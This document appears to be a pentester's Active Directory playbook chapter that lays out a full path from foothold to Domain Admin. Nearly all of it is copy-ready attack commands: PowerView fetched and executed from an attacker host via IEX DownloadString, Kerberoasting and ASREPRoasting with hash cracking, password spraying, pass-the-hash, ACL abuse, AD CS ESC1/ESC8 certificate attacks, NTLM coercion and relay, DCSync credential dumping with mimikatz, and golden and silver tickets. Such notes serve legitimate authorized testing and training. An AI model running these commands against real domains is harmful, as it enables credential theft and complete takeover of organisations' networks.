# 06 · Active Directory

> Phase goal: Enumerate the domain, find attack paths, escalate to Domain Admin.
> Always enumerate before attacking. BloodHound first, exploit second.

---

## Methodology

```
1. Confirm domain context — whoami /all, net user /domain
2. Enumerate domain users, groups, computers
3. Run BloodHound — find shortest path to DA
4. Check for Kerberoastable / ASREPRoastable accounts
5. Check ACL misconfigurations
6. Check AD CS (certificate templates) for ESC1/ESC4/ESC8
7. Lateral movement to higher-privilege accounts
8. DCSync / dump credentials → Domain Admin
```

---

## Initial Domain Enumeration

### From Windows foothold

```powershell
# Basic domain info
whoami /all
net user /domain
net group /domain
net group "Domain Admins" /domain
net group "Domain Controllers" /domain

# PowerView
IEX(New-Object Net.WebClient).DownloadString("http://$HOST:8080/PowerView.ps1")
Get-Domain
Get-DomainUser | select samaccountname, description
Get-DomainGroup | select name
Get-DomainComputer | select dnshostname, operatingsystem
Get-DomainGPO | select displayname
```

### From Linux foothold (with creds)

```bash
# NetExec
nxc smb $TARGET -u <user> -p <pass> --users
nxc smb $TARGET -u <user> -p <pass> --groups
nxc smb $TARGET -u <user> -p <pass> --computers

# impacket
impacket-GetADUsers -all <domain>/<user>:<pass> -dc-ip $TARGET
impacket-ldapdomaindump -u '<domain>\<user>' -p '<pass>' ldap://$TARGET
```

---

## BloodHound

```bash
# Collector — from Linux
bloodhound-python -u <user> -p <pass> -d <domain> -ns $TARGET -c All
# Drag JSON files into BloodHound GUI

# Collector — from Windows (SharpHound)
.\SharpHound.exe -c All --zipfilename bh_output.zip
# Download zip → import into BloodHound GUI

# Key BloodHound queries
# Shortest path to Domain Admins
# Find all Kerberoastable users
# Find all ASREPRoastable users
# Find principals with DCSync rights
# Find computers where DA is logged in
```

---

## Kerberoasting

```bash
# From Linux
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip $TARGET -request \
  -outputfile recon/kerberoast_hashes.txt

# From Windows
.\Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt

# Crack hashes — mode depends on encryption type (RC4 vs AES)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt   # RC4 ($krb5tgs$23$)
hashcat -m 19600 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt   # AES128 ($krb5tgs$17$)
hashcat -m 19700 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt   # AES256 ($krb5tgs$18$)
john --wordlist=/usr/share/wordlists/rockyou.txt kerberoast_hashes.txt
```

---

## ASREPRoasting

```bash
# From Linux — no creds needed if account has no pre-auth
impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip $TARGET \
  -format hashcat -outputfile recon/asrep_hashes.txt

# With creds
impacket-GetNPUsers <domain>/<user>:<pass> -dc-ip $TARGET \
  -request -format hashcat -outputfile recon/asrep_hashes.txt

# Crack
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## Password Spraying

```bash
# NetExec — spray carefully (watch lockout policy)
nxc smb $TARGET -u users.txt -p '<password>' --continue-on-success
nxc smb $TARGET -u <user> -p <pass> --pass-pol   # check lockout policy first

# Kerbrute
./kerbrute passwordspray -d <domain> --dc $TARGET users.txt '<password>'
```

---

## Pass-the-Hash

```bash
# NetExec
nxc smb $TARGET -u <user> -H <NTLM_hash>

# Evil-WinRM
evil-winrm -i $TARGET -u <user> -H <NTLM_hash>

# impacket
impacket-psexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
impacket-wmiexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
```

---

## Pass-the-Ticket

```bash
# Export tickets (Windows)
.\Rubeus.exe dump /nowrap

# Import ticket (Linux)
export KRB5CCNAME=<ticket.ccache>
impacket-psexec <domain>/<user>@$TARGET -k -no-pass
```

---

## ACL Attacks

```bash
# GenericAll on user → reset password
Set-DomainUserPassword -Identity <target_user> -AccountPassword \
  (ConvertTo-SecureString 'NewP@ss123!' -AsPlainText -Force) -Verbose

# GenericAll on group → add member
Add-DomainGroupMember -Identity '<group>' -Members '<user>'

# WriteDACL → give DCSync rights
Add-DomainObjectAcl -TargetIdentity '<domain>' -PrincipalIdentity '<user>' \
  -Rights DCSync

# ForceChangePassword
Set-DomainUserPassword -Identity <target_user> \
  -AccountPassword (ConvertTo-SecureString 'P@ss123!' -AsPlainText -Force)
```

Linux-side equivalent with bloodyAD:

```bash
bloodyAD -u <user> -p <pass> -d <domain> --host $TARGET get writable
bloodyAD -u <user> -p <pass> -d <domain> --host $TARGET set password <target_user> 'NewP@ss123!'
```

---

## AD CS (Certificate Services)

```bash
certipy find -u <user> -p <pass> -dc-ip $TARGET -vulnerable
```

| Template misconfig | What makes it vulnerable | Exploit |
| --- | --- | --- |
| ESC1 | Enrollee supplies subject + client-auth EKU + low-priv enrollment rights | `certipy req -u <user> -p <pass> -target $TARGET -ca <CA-NAME> -template <Template> -upn administrator@<domain>` |
| ESC4 | Low-priv principal has write access to the template object (ACL) | Overwrite the template to be ESC1-vulnerable, then exploit as above |
| ESC8 | Web enrollment (`/certsrv/`) reachable + NTLM relay not blocked | Coerce a machine account auth, relay it to `/certsrv/certfnsh.asp` with `ntlmrelayx.py -t http://$TARGET/certsrv/certfnsh.asp --adcs` |

Authenticate with the resulting certificate:

```bash
certipy auth -pfx cert.pfx -dc-ip $TARGET
```

---

## NTLM Relay via Coercion

```bash
# Coerce a machine account to authenticate to you
petitpotam.py -u <user> -p <pass> $HOST $TARGET
coercer.py coerce -u <user> -p <pass> -t $TARGET -l $HOST

# Relay the coerced auth (to SMB, LDAP, or ADCS web enrollment)
impacket-ntlmrelayx -tf targets.txt -smb2support
```

See [03 · Lateral Movement](03-lateral-movement.md#ntlm-relay) for the general (non-AD-CS) relay flow.

---

## DCSync

```bash
# From Linux (requires DCSync rights)
impacket-secretsdump <domain>/<user>:<pass>@$TARGET

# From Windows (Mimikatz)
.\mimikatz.exe "lsadump::dcsync /domain:<domain> /user:krbtgt" exit
.\mimikatz.exe "lsadump::dcsync /domain:<domain> /all /csv" exit
```

---

## Golden / Silver Tickets

```bash
# Golden Ticket (needs krbtgt hash)
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<domain> \
  /sid:<domain_SID> /krbtgt:<krbtgt_hash> /ptt" exit

# Silver Ticket (service ticket)
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<domain> \
  /sid:<domain_SID> /target:<service_host> /service:cifs \
  /rc4:<service_account_hash> /ptt" exit
```

---

## Lateral Movement

```bash
# WinRM
evil-winrm -i $TARGET -u <user> -p <pass>

# PsExec
impacket-psexec <domain>/<user>:<pass>@$TARGET

# WMI
impacket-wmiexec <domain>/<user>:<pass>@$TARGET

# SMB exec
nxc smb $TARGET -u <user> -p <pass> -x "whoami"
nxc winrm $TARGET -u <user> -p <pass> -x "whoami"
```

---

## Checklist — AD Complete?

- [ ] BloodHound data collected and imported
- [ ] Attack path to DA identified
- [ ] Kerberoastable / ASREPRoastable accounts checked
- [ ] ACL misconfigs checked
- [ ] AD CS templates checked (`certipy find -vulnerable`)
- [ ] DA credentials obtained
- [ ] DCSync run — krbtgt hash dumped
- [ ] Domain Admin shell obtained
- [ ] All findings documented in SysReptor

---

*[← Back to Index](./README.md)*
